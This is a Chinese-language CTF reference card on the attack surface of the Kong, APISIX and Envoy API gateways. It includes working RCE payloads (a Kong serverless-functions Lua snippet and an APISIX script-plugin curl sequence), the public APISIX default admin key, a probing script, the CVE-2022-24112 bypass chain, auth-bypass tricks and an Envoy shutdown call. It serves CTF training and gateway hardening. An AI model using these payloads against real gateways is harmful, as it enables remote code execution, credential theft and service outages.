---
title: CTF Web - API 网关攻击面（Kong / APISIX / Envoy）
categories: ["web"]
topics:
  - Kong Admin API
  - APISIX Admin API
  - Envoy admin
  - 网关插件滥用
signals:
  - 8001/9180/9901 端口开放
  - "响应头含 X-Kong- / Server: APISIX / server: envoy"
  - /apisix/admin 或 /config_dump 可访问
  - 404 页面带有网关特有的 JSON 结构
load_when: 目标疑似部署了 API 网关、需要判断管理面暴露与插件滥用时加载本文
---

# CTF Web - API 网关攻击面（Kong / APISIX / Envoy）

> **适用版本**：Kong 2.x–3.x、APISIX 2.x–3.x、Envoy 1.2x
> **最后更新**：2026-12-08
> **覆盖**：管理面未授权、默认凭据、插件代码执行、IP 限制绕过
> **参考**：见文末

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

> **与相邻卡片的分工**：`web-http-method-override.md` 讲的是“请求方法层面的覆盖机制”（`X-HTTP-Method-Override`、`_method` 参数、`Allow` 头差异），属于单个请求如何被网关或框架改写；本文讲的是“网关自身的控制面”——管理 API 暴露、插件配置写入、默认凭据与网关侧的认证/限流绕过。前者是打业务应用，后者是打基础设施；若目标同时存在两者，先拿网关控制面，再用方法覆盖去打上游应用。

## 识别与 Triage

API 网关是“所有请求的必经之地”：数据面负责转发、鉴权、限流，管理面负责写路由与插件。**管理面一旦暴露，攻击者拿到的不是某个服务，而是全局路由表和所有插件配置的写权限**——可以新增一条路由把任意 `Host`/`Path` 指到内网，也可以用 `serverless-functions`/`script` 这类插件在网关进程里直接执行代码。CTF 里网关题的关键往往不是“绕过鉴权”，而是“发现管理员忘了关 8001/9180/9901”。

先做被动指纹，再做主动探测。被动看响应头，主动打已知管理端口，两步都别省：很多题只改了一个小配置（比如把 admin 监听从 `127.0.0.1` 改成 `0.0.0.0`），其他全是官方默认值。

| 响应特征 | 推断 |
| --- | --- |
| `X-Kong-Proxy-Latency` / `X-Kong-Upstream-Latency` 响应头 | Kong 数据面（8000/8443），两个值分别是网关自身耗时与上游耗时 |
| `Server: APISIX/x.y.z` + `X-APISIX-*` 头 | APISIX 数据面（9080/9443） |
| `server: envoy` + `x-envoy-upstream-service-time` | Envoy（可能是 Istio sidecar，管理面通常只在 127.0.0.1:9901） |
| `8001/` 返回 `{"tagline":"Welcome to kong",...}` | Kong Admin API 未授权，可直接 CRUD |
| `8001/routes` 返回 `{"data":[],"next":null}` | Kong Admin 可用且当前无路由（空库，典型新部署） |
| `9180/apisix/admin/routes` 返回 401 且 body 含 `{"message":"..."}` | APISIX Admin 存在，需要 `X-API-KEY` |
| `9901/server_info` 返回含 `"version"`/`"state"` 的 JSON | Envoy admin 暴露，可继续 `/config_dump` |
| 404 页面返回 `{"message":"no Route matched with those values"}` | Kong 在但没匹配到路由（说明网关是活的，路由表可写） |
| `/apisix/admin/routes` 返回 `{"error_msg":"..."}` | APISIX Admin 的错误结构；注意 401 与 404 都是 JSON |

## 核心知识点

### Kong 管理面与默认部署

Kong 的端口分工固定：`8000` proxy、`8443` proxy-ssl、`8001` Admin API、`8444` Admin SSL、`8100` status（`status_listen`，返回 `{"database":{"reachable":true},"server":{...}}`）。Kong 2.x/3.x 的 `admin_listen` 默认是 `127.0.0.1:8001`，但官方 Docker 镜像、Helm chart 与大量编排模板会显式改成 `0.0.0.0:8001` 以便“远程管理”，这正是 CTF 里最常见的入口。

Admin API 是一套 REST CRUD：`/routes`、`/services`、`/plugins`、`/consumers`、`/upstreams`、`/targets`、`/certificates`、`/snis`、`/key-auths`。写一条通往内网的路由只需要两步：`POST /services`（`url` 指向上游）→ `POST /routes`（`paths` + `service.id`）。DB-less 模式下配置由 `kong.yml` 声明式加载，文件头必须有 `_format_version: "3.0"`；此时 Admin API 变成只读，写操作返回 `405 operation unsupported`，但 `POST /config` 可以整体替换配置（能打则等价于拿到全部路由）。

判断 DB 模式的小技巧：`GET /` 的 `configuration.database` 字段为 `off` 即 DB-less；`GET /status` 里 `database.reachable` 为 `false` 也指向 DB-less 或 DB 挂了。

### Kong 插件滥用

Kong 的插件是“配置即代码”，管理面可写就意味着可以把插件挂到任意 route/service 上：

- `key-auth` / `jwt` / `oauth2` 的 `config.anonymous`：未携带凭据的请求会被映射成某个匿名 consumer。若该 consumer 恰好属于某个 ACL 组或带高权限，等于认证被绕过。
- `request-transformer`：`config.add.headers` 可以给上游追加任意头，例如 `X-Forwarded-User: admin`、`X-Real-IP: 127.0.0.1`，绕过上游基于头的鉴权或 IP 白名单。
- `serverless-functions`（3.x 已弃用但可加载）：`access` / `header_filter` / `body_filter` / `log` 四个字段直接放 Lua 源码，`kong.response.exit(200, body)` 可把命令输出回显给客户端。能否 `os.execute` 取决于 `kong.conf` 的 `untrusted_lua`：默认 `sandbox` 会拦截 `os`/`io`，设为 `on` 才能 RCE；即使在 sandbox 下，仍可用 `kong.service.request.set_path` 做 SSRF、用 `kong.response.exit` 伪造响应。
- `pre-function` / `post-function`：`serverless-functions` 的替代品，`access` 阶段同样执行 Lua，效果一致。

CTF 中的常见组合：管理面未授权 → 给已有 route `PATCH /routes/{id}` 挂上 `serverless-functions` → 访问该 route 的 path → flag 直接在响应体里。

### APISIX 管理面与默认 Key

APISIX 端口：`9080` 数据面 HTTP、`9443` 数据面 HTTPS、`9180` Admin API、`9091` Prometheus。Admin API 用 `X-API-KEY` 头认证，而 `config-default.yaml` 里长期存在示例默认 key：

```
edd1c9f034335f136f87ad84b625c8f1
```

接口以 `/apisix/admin/` 为前缀：`routes`、`services`、`upstreams`、`consumers`、`ssls`、`global_rules`、`plugin_metadata`、`plugins/list`、`schema`。和 Kong 不同，APISIX 的写入是 `PUT /apisix/admin/routes/{id}` 整体覆盖，body 里 `uri` + `plugins` 即可，改完立即生效（etcd watch），不需要等重载。

`script` 插件是最短路径的代码执行：路由 plugins 里放一段返回 `_M` 表的 Lua，`_M.access(conf, ctx)` 在请求进入时执行，`io.popen` + `core.response.exit` 就能回显命令结果。`proxy-rewrite` 的 `regex_uri` 则常用于把请求改写到内网路径（SSRF 式打点）。

CVE-2022-24112 是必记的一条：`batch-requests` 插件允许把多个子请求打包，子请求走的是数据面却能被引导到 Admin API；配合伪造 `X-REAL-IP: 127.0.0.1` 可绕过 Admin 的 `ip-restriction`（默认只允许 127.0.0.1 访问 admin）。利用前提是攻击者已知/猜到 admin key，或目标把 admin 暴露在数据面同端口上。利用链：`POST /apisix/batch-requests` 内嵌一个指向 `/apisix/admin/routes` 的 PUT，body 里带 `script` 插件。

### Envoy 管理面

Envoy 的 admin 默认监听 `127.0.0.1:9901`，是纯只读+少量写操作的 HTTP 接口：

- `/config_dump`：完整配置快照，含 `static_resources.clusters` 的上游地址、`listeners` 的 filter chain、`tls_context` 里的证书链。加 `?include_eds` 可带 endpoint 发现数据；`?resource=clusters` 可只取一段。
- `/clusters?format=json`：上游集群与健康状态；`/stats?format=json`：计数器（默认是 Prometheus 文本，必须加 `format=json`）。
- `/server_info`、`/listeners`、`/runtime`、`/certs`、`/ready`：版本、监听器、运行时开关、证书。
- 写操作：`POST /logging?level=debug` 改日志级别（可用来刷日志/掩盖），`POST /quitquitquit` 直接退出进程（CTF 里慎用，等于 DoS）。

读到 `config_dump` 后重点看两类东西：`ext_authz` 的 gRPC 地址（认证服务往往在同一内网）、`jwt_authn` 的 `issuer`/`remote_jwks`（可据此伪造 token）；`lua` filter 的 `inline_code` 里偶尔硬编码了上游凭据。

### 三平台管理面速查

| 平台 | 管理面地址 | 认证方式 | 只读探测 | 写操作 |
| --- | --- | --- | --- | --- |
| Kong Admin | `:8001` / `:8444` | 默认无；企业版 RBAC token | `GET /routes`、`/services`、`/plugins` | `POST /services`、`PATCH /routes/{id}`、`POST /config` |
| Kong Status | `:8100/status` | 无 | `GET /status` 看 DB 可达性 | 无（纯只读） |
| APISIX Admin | `:9180/apisix/admin` | `X-API-KEY` | `GET /routes`、`/plugins/list` | `PUT /routes/{id}`、`PUT /global_rules/{id}` |
| APISIX Prometheus | `:9091/metrics` | 无 | `GET /metrics` 泄露路由名与上游 | 无 |
| Envoy admin | `127.0.0.1:9901` | 无 | `GET /config_dump`、`/clusters`、`/server_info` | `POST /logging?level=`、`POST /quitquitquit` |
| Konga（Kong GUI） | 默认 `:1337` | 登录（常弱口令） | 图形化浏览全部实体 | 同 Admin API |
| APISIX Dashboard | 默认 `:9000` | 登录（`admin`/`admin` 常见） | 图形化浏览 | 同 Admin API |

### 网关侧认证与限流的通用绕过

网关把鉴权、限流、IP 控制都收到自己身上，于是“改网关配置”往往比“逆应用的鉴权逻辑”更省事。下面几类问题在三个平台上都出现过：

- **路径归一化差异**：Kong 的 `paths` 支持 `regex`，APISIX 的 `uri` 支持 `/*` 通配。当白名单只放了 `/api/public/*`，而路由前缀又匹配 `//api/../admin` 这类路径时，会出现“网关认为命中公开路由、上游解析成管理路由”的错位。测试统一加 `curl --path-as-is`，别让客户端先归一化。
- **Host 头选路**：多租户网关常按 `Host`/`:authority` 选 route。管理后台若只在 `admin.internal` 下可达，直接改 `Host` 头就可能命中，不需要任何凭据。
- **限流键伪造**：`rate-limiting`（Kong）/ `limit-req`（APISIX）默认按 `remote_addr` 或 consumer 计数；键配成 IP 时用 `X-Forwarded-For`/`X-REAL-IP` 伪造即可，键配成 `http_x_api_key` 时换个随机值即可。
- **IP 白名单的前提**：`ip-restriction` 信任的是“网关看到的对端地址”。前面还有一层反代、或 `real_ip` 模块配错时，`X-Forwarded-For` 会被采信，白名单形同虚设。
- **JWT 校验宽松**：Kong 的 `jwt` 插件若不校验 `alg`，可试 `alg: none`；APISIX 的 `jwt-auth` 要注意 `key_claim_name` 与实际 claim 的对应关系，换 claim 名有时能命中未校验分支。
- **`ext_authz` 的 fail-open**：Envoy 的 `failure_mode_allow: true` 表示认证服务不可达时放行。若 authz 服务与网关同容器或同 Pod，先打挂它再请求。

> 这六条的共同点：**网关本身没被攻破，被攻破的是它对“请求长什么样”的假设**。CTF 里遇到“认证看起来很严但处处能过”的目标，先从这几条里挑一条试。

## 攻击链与解题流程

### Step 1：端口与服务指纹

> **目的**：定位管理面
> **命令**：`nmap -p 8000,8001,8443,8444,9080,9180,9091,9901,10000 <target>`；`curl -s http://target:8001/` 看是否返回 Kong 的 JSON
> **失败分支**：管理面绑定 127.0.0.1 时，需要先找 SSRF 或同主机上的其他服务绕过

补充：Kong 的 `/` 返回 `tagline` 与 `configuration`；APISIX 的 `9180/apisix/admin/routes` 无 key 返回 401；Envoy `9901/server_info` 返回 `{"version":"...","state":"LIVE"}`。三个都命中时按“先易后难”排序：APISIX（默认 key）→ Kong（无认证）→ Envoy（要 SSRF）。

### Step 2：确认管理面是否未授权

> **目的**：把“端口开着”变成“能写配置”
> **命令**：`curl -s http://target:8001/routes`；`curl -s -H "X-API-KEY: edd1c9f034335f136f87ad84b625c8f1" http://target:9180/apisix/admin/routes`；`curl -s http://target:9901/config_dump | head -c 500`
> **失败分支**：APISIX 401 说明 admin 活着但 key 不对，转去翻 `config-default.yaml` 泄露、docker-compose、`.env`、Git 历史；Kong 405 说明是 DB-less 只读

### Step 3：枚举现有资产

> **目的**：找 flag 的落点与既有鉴权模型
> **命令**：Kong `GET /services`、`/routes`、`/consumers`、`/plugins`、`/upstreams`；APISIX `GET /apisix/admin/services`、`/routes`、`/consumers`、`/upstreams`、`/plugins/list`
> **失败分支**：路由里全是 `*.internal` 域名时，说明 flag 在内网服务上，需要利用网关做 SSRF 或加一条指向内网的路由

看 `services[].url` 里的 `http://user:pass@host`（Basic 凭据常内嵌在 URL 里）；看 `consumers` 下的 `keyauth_credentials`（2.x 返回明文 `key`，3.x 起部分字段会被掩码，需实测）；看 `plugins` 里有没有已经挂好的 `request-transformer`，直接改它的 `add.headers` 比新建插件更隐蔽。

### Step 4：注入插件或改写路由

> **目的**：从“能读配置”升级到“能执行代码/能转发到 flag”
> **命令**：Kong `PATCH /routes/{id}` 挂 `serverless-functions`；APISIX `PUT /apisix/admin/routes/pwn` 挂 `script`；Envoy 无直接写配置能力，转 `/config_dump` 找上游
> **失败分支**：Kong 插件被 `untrusted_lua=sandbox` 拦住时，改用 `request-transformer` 注入头骗上游；APISIX 若禁用 `script` 插件（`plugins` 白名单），看 `/plugins/list` 里还剩什么

Kong 的最小可用 payload（挂在 route 上，`access` 阶段执行）：

```json
{"name":"serverless-functions","config":{"access":["local f = io.popen('cat /flag')","local out = f:read('*a')","return kong.response.exit(200, out)"]}}
```

APISIX 的对应写法见“工具与脚本模板”第二段。

### Step 5：拿到上游凭据或 RCE

> **目的**：把网关权限兑换成 flag
> **命令**：`curl -s http://target:9080/pwn`（APISIX script 已挂）；Kong 则 `curl -s http://target:8000/<route_path>`
> **失败分支**：命令无回显时，把结果写进响应头（`header_filter` 里 `kong.response.set_header`）或用 DNS/HTTP 外带；容器里没有 `cat`/`sh` 时改用 Lua 的 `io.open` 直接读文件

注意：网关进程的权限通常高于业务进程（很多镜像以 root 跑），`/flag`、`/proc/1/environ`、`/etc/kong/kong.conf` 都值得读；`kong.conf` 里可能还有 DB 密码和 `pg_host`，可继续横向。

### Step 6：清理与收尾

> **目的**：CTF 里通常不要求，但真实场景与“可重复利用”的靶场要还原
> **命令**：`DELETE /routes/pwn`、`DELETE /plugins/{id}`、把 `PATCH` 过的 route 还原；Envoy 把 `/logging` 级别改回去
> **失败分支**：改坏了原路由导致业务 502 时，先 `GET /routes/{id}` 存一份原始 JSON 再动手（动手前就该存）

## 常见变体与绕过

| 变体 | 触发条件 | 关键手法 | 备注 |
| --- | --- | --- | --- |
| Kong Admin 无认证 | 8001 监听 0.0.0.0 | 直接 `POST /services` + `/routes`，或 PATCH 现有 route 挂插件 | 最常见，优先试 |
| Kong Admin 仅 127.0.0.1 | 默认配置 | 找 SSRF、容器内其他服务、`--network host` 场景 | 需要第二跳 |
| Kong DB-less 只读 | `database: off` | `POST /config` 整体替换 declarative 配置 | 3.x 支持，等价全量写 |
| APISIX 默认 Admin Key | 未改 `config-default.yaml` | `X-API-KEY: edd1c9f...` 直接 PUT route | 默认 key 是公开的 |
| APISIX 伪造 `X-REAL-IP` | admin 有 `ip-restriction` | CVE-2022-24112，配合 `batch-requests` 打 admin | 需已知/猜中 key |
| `batch-requests` 插件 | 插件白名单含它 | 把 admin 请求塞进数据面子请求 | 绕过端口隔离 |
| Kong `anonymous` 消费组 | key-auth/jwt 配了 anonymous | 不带凭据即被当成该 consumer | 看 consumer 的 ACL 组 |
| `request-transformer` 注入头 | 上游信 `X-Forwarded-*`/`X-User` | `add.headers` 追加管理员身份 | 比 RCE 更隐蔽 |
| Envoy `/config_dump` 泄露 | 9901 可达 | 读 clusters 地址、TLS 证书、ext_authz 地址 | 常配 Istio |
| `ext_authz` fail-open | 认证服务不可达 | 打挂/绕开 authz 服务后请求被放行 | 看 `failure_mode_allow` |
| 路由匹配优先级 | 存在 `/api/*` 与 `/api/admin/*` | 用 `//`、`..;/`、大小写差异命中低权限 route | 类似路径混淆 |

## 工具与脚本模板

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| `curl` | 任意 | 手工打 Admin API，最通用 |
| `nmap` | 7.x | 端口发现，`-sV` 识别网关 |
| `jq` | 1.6+ | 解析 `/config_dump`、`/routes` 的大 JSON |
| `nuclei` | 2.x/3.x | `-tags kong,apisix,envoy` 跑社区模板 |
| `konga` | 任意 | Kong 的 Web 管理端，暴露时可直接图形化 CRUD |
| `apisix-dashboard` | 2.x/3.x | APISIX 管理面板，默认 9000，常与 9180 一起暴露 |
| `python3` | 3.8+ | 下面的三平台探测脚本 |

### 模板 1：Kong / APISIX / Envoy 管理面探测

```python
#!/usr/bin/env python3
"""gateway_triage.py - 三平台管理面探测（仅用于授权靶场）"""
import json
import urllib.request
import urllib.error

TIMEOUT = 5
APISIX_DEFAULT_KEY = "edd1c9f034335f136f87ad84b625c8f1"


def http(url, headers=None, method="GET", data=None):
    req = urllib.request.Request(url, method=method, data=data, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
            return r.status, dict(r.headers), r.read(200_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(20_000).decode("utf-8", "replace")
    except Exception as e:  # 连接失败/超时
        return 0, {}, repr(e)


def probe_kong(host):
    for port in (8001, 8444):
        st, _, body = http(f"http://{host}:{port}/")
        if st == 200 and '"tagline"' in body:
            st2, _, routes = http(f"http://{host}:{port}/routes")
            print(f"[+] Kong Admin 未授权: {host}:{port}  /routes={st2}")
            print("    ", routes[:200])
            return True
    return False


def probe_apisix(host):
    for port in (9180, 9080):
        url = f"http://{host}:{port}/apisix/admin/routes"
        st, _, body = http(url, {"X-API-KEY": APISIX_DEFAULT_KEY})
        if st == 200 and ('"list"' in body or '"total"' in body):
            print(f"[+] APISIX Admin 默认 key 可用: {host}:{port}")
            return True
        if st in (401, 403):
            print(f"[*] APISIX Admin 存在但 key 错误: {host}:{port}")
    return False


def probe_envoy(host):
    st, _, body = http(f"http://{host}:9901/server_info")
    if st == 200:
        try:
            info = json.loads(body)
        except json.JSONDecodeError:
            info = {}
        print(f"[+] Envoy admin 暴露: {host}:9901  version={info.get('version')}")
        st2, _, dump = http(f"http://{host}:9901/config_dump")
        print(f"    /config_dump -> {st2}, {len(dump)} bytes")
        return True
    return False


if __name__ == "__main__":
    import sys

    target = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    for fn in (probe_kong, probe_apisix, probe_envoy):
        try:
            fn(target)
        except Exception as e:
            print(f"[-] {fn.__name__} failed: {e!r}")
```

### 模板 2：APISIX `script` 插件命令执行

```bash
ADMIN=http://target:9180
KEY=edd1c9f034335f136f87ad84b625c8f1

# 1) 确认 admin key 有效
curl -s -H "X-API-KEY: $KEY" "$ADMIN/apisix/admin/routes" | jq '.total'

# 2) 建一条 /pwn 路由，access 阶段执行命令并回显
curl -s -X PUT "$ADMIN/apisix/admin/routes/pwn" \
  -H "X-API-KEY: $KEY" -H "Content-Type: application/json" \
  -d '{
    "uri": "/pwn",
    "plugins": {
      "script": "local _M = {}\nfunction _M.access(conf, ctx)\n  local core = require(\"apisix.core\")\n  local f = io.popen(\"id; cat /flag 2>&1\")\n  local out = f:read(\"*a\")\n  f:close()\n  return core.response.exit(200, out)\nend\nreturn _M"
    }
  }'

# 3) 触发（走数据面 9080）
curl -s http://target:9080/pwn

# 4) 清理
curl -s -X DELETE "$ADMIN/apisix/admin/routes/pwn" -H "X-API-KEY: $KEY"
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 把 `X-Kong-Proxy-Latency` 当上游特征 | 误判上游是 Kong | 该头是 Kong 自己加的；上游特征看 `Server` 与业务头，或 `X-Kong-Upstream-Latency` 是否存在 |
| APISIX 的 401 与 404 都返回 JSON | 看到 JSON 就以为打穿了 | 读 body：401 是 `{"message":...}`，404 是 `{"error_msg":...}`；只有 200 且带 `"list"`/`"total"` 才算成功 |
| `serverless-functions` 写进去不执行 | 访问 route 无回显 | 查 `kong.conf` 的 `untrusted_lua`，默认 `sandbox` 会拦 `os`/`io`；且插件须挂在被匹配的 route/service 上 |
| Envoy `/stats` 返回纯文本 | 用 `jq` 解析失败 | 默认是 Prometheus 文本，必须加 `?format=json`；`/clusters` 同理 |
| 创建路由后立刻请求 404 | 以为写入失败 | DB 模式有 `db_update_frequency`（默认 5s）缓存；DB-less 需 `POST /config` 后等 router 重载 |
| Kong DB-less 下 POST 失败 | 返回 `405 operation unsupported` | `GET /` 看 `configuration.database` 是否为 `off` |
| APISIX 端口记混 | 打 `9080/apisix/admin` 一直 404 | 9180 才是 admin；9080 是数据面 |
| Admin key 改了但以为是默认值 | 401 反复出现 | 默认 key 只在示例配置里；查 `/plugins/list` 系统的 `X-API-KEY` 大小写（头名不敏感、值敏感） |
| Istio sidecar 的 9901 打不通 | 连接被拒 | admin 只绑 127.0.0.1，需要 SSRF 或进 Pod |
| `/config_dump` 输出过大刷爆终端 | 看不清结构 | `curl --max-time 10 ... | jq '.configs[].dynamic_clusters'` 分段取 |

## 进阶方向

- Kong DB-less 的声明式配置与 `POST /config` 的组合：一次写入可覆盖全部路由，比逐条 CRUD 更适合“拿到即用”。
- APISIX 的 `global_rules` 与 `plugin_metadata`：全局插件会影响所有路由，改一处即可对所有流量注入头或限流策略。
- 从 Envoy `config_dump` 反推认证体系：读 `jwt_authn` 的 `issuer` 与 `remote_jwks`，若 jwks 在同内网可直接拉公钥伪造 token；读 `ext_authz` 地址做横向。
- 网关作为 SSRF 跳板：`proxy-rewrite`/`request-transformer`/`ext_authz` 都能把请求导向内网，配合 `127.0.0.1:9901`/`127.0.0.1:8001` 打本机管理面。
- 与 `web-http-method-override.md` 衔接：拿到网关控制面后，用方法覆盖/路径混淆去打上游应用层，形成“基础设施 → 应用”的完整链。

## 参考来源

1. [Kong Admin API](https://docs.konghq.com/gateway/latest/admin-api/) — 访问于 2026-12-08
2. [Kong Configuration Reference（untrusted_lua 等）](https://docs.konghq.com/gateway/latest/reference/configuration/) — 访问于 2026-12-08
3. [Kong serverless-functions 插件](https://docs.konghq.com/hub/kong-inc/serverless-functions/) — 访问于 2026-12-08
4. [Apache APISIX Admin API](https://apisix.apache.org/docs/apisix/admin-api/) — 访问于 2026-12-08
5. [Apache APISIX script 插件](https://apisix.apache.org/docs/apisix/plugins/script/) — 访问于 2026-12-08
6. [Apache APISIX ip-restriction 插件](https://apisix.apache.org/docs/apisix/plugins/ip-restriction/) — 访问于 2026-12-08
7. [Envoy administration interface](https://www.envoyproxy.io/docs/envoy/latest/operations/admin) — 访问于 2026-12-08
8. [NVD - CVE-2022-24112](https://nvd.nist.gov/vuln/detail/CVE-2022-24112) — 访问于 2026-12-08
